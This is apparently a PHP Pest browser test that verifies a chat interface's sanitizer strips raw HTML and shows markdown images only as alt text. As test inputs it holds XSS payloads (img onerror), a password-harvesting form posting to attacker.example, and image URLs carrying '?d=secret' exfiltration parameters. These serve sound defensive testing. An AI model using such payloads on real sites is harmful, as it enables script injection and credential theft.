<?php

declare(strict_types=1);

use App\Models\User;
use App\Web\Chats\Controllers\ChatPageController;
use Pest\Browser\Api\AwaitableWebpage;
use Tests\Helpers\ChatBrowser;

mutates(ChatPageController::class);

beforeEach(function (): void {
    $user = User::factory()->withWorkspace()->create();
    $conversationId = ChatBrowser::seedConversation($user, $user->currentWorkspace->getKey(), 'sanitizer');

    $this->openChat = fn (): AwaitableWebpage => ChatBrowser::logIn($user, $user->currentWorkspace->slug, $conversationId);
});

it('strips raw HTML the server strips while keeping chips and tables', function (): void {
    $page = ($this->openChat)();

    drawReplies($page, [
        ['content' => "Hello\n\n<form action=\"https://attacker.example/steal\" method=\"post\"><input name=\"pw\"><button>Go</button></form>\n\n<style>body{outline:9px solid lime}</style>\n\n<img src=x onerror=\"window.xssFired = 1\">"],
        ['content' => 'See [Acme Robotics](/r/company/01ABC) for details.'],
        ['content' => "| A | B |\n| - | - |\n| 1 | 2 |"],
        ['content' => 'Still writing <form><input name="pw"><button>Go</button></form><style>body{outline:9px solid lime}</style><img src=x onerror="window.xssFired = 1">', 'rendered' => false],
    ]);

    $page->assertCount('[data-assistant-bubble]', 4);

    $drawn = $page->script(<<<'JS'
        (() => {
            const [attack, chip, table, streaming] = document.querySelectorAll('[data-assistant-bubble]');
            const texts = [attack, streaming].map((reply) => reply.querySelector('p').parentElement);
            const planted = 'form, input, button, style, img, [onerror], [action]';

            return {
                starts: texts.map((text) => text.textContent.trim().split(/\s/)[0]),
                planted: texts.flatMap((text) => [...text.querySelectorAll(planted)].map((element) => element.outerHTML)),
                outline: getComputedStyle(document.body).outlineStyle,
                hasFired: window.xssFired === 1,
                chips: [...chip.querySelectorAll('a.chat-chip')].map((link) => [link.getAttribute('href'), link.textContent]),
                headings: [...table.querySelectorAll('[role=region] th')].map((heading) => heading.textContent),
            };
        })()
    JS);

    expect($drawn)->toBe([
        'starts' => ['Hello', 'Still'],
        'planted' => [],
        'outline' => 'none',
        'hasFired' => false,
        'chips' => [['/r/company/01ABC', 'Acme Robotics']],
        'headings' => ['A', 'B'],
    ]);

    $page->assertNoJavaScriptErrors();
});

it('shows an image as its alt text and paints no img element', function (): void {
    $page = ($this->openChat)();

    drawReplies($page, array_map(fn (string $content): array => ['content' => $content], [
        'Start ![logo](https://example.com/a.png?d=secret)',
        'Start ![](https://example.com/a.png?d=secret)',
        'Start ![the **big** <b onmouseover=x> logo](https://example.com/a.png)',
        'Start [![logo](https://example.com/a.png)](https://example.com)',
        'Start <img src=x onerror="window.xssFired = 1"> there',
        'Start ![logo](https://example.com/a.png) [site](https://example.com) [Acme](/r/company/01ABC)',
    ]));

    $page->assertCount('[data-assistant-bubble]', 6);

    $drawn = $page->script(<<<'JS'
        (() => [...document.querySelectorAll('[data-assistant-bubble]')].map((reply) => {
            const text = reply.querySelector('p');

            return {
                text: text.textContent.replace(/\s+/g, ' ').trim(),
                marked: text.querySelectorAll('img, strong, b').length,
                namesFile: text.innerHTML.includes('a.png'),
                links: [...text.querySelectorAll('a')].map((link) => [link.getAttribute('href'), link.textContent, link.matches('.chat-chip')]),
            };
        }))()
    JS);

    expect($drawn)->toBe([
        ['text' => 'Start logo', 'marked' => 0, 'namesFile' => false, 'links' => []],
        ['text' => 'Start', 'marked' => 0, 'namesFile' => false, 'links' => []],
        ['text' => 'Start the big <b onmouseover=x> logo', 'marked' => 0, 'namesFile' => false, 'links' => []],
        ['text' => 'Start logo', 'marked' => 0, 'namesFile' => false, 'links' => [['https://example.com', 'logo', false]]],
        ['text' => 'Start there', 'marked' => 0, 'namesFile' => false, 'links' => []],
        ['text' => 'Start logo site Acme', 'marked' => 0, 'namesFile' => false, 'links' => [['https://example.com', 'site', false], ['/r/company/01ABC', 'Acme', true]]],
    ])->and($page->script('window.xssFired === 1'))->toBeFalse();

    $page->assertNoJavaScriptErrors();
});
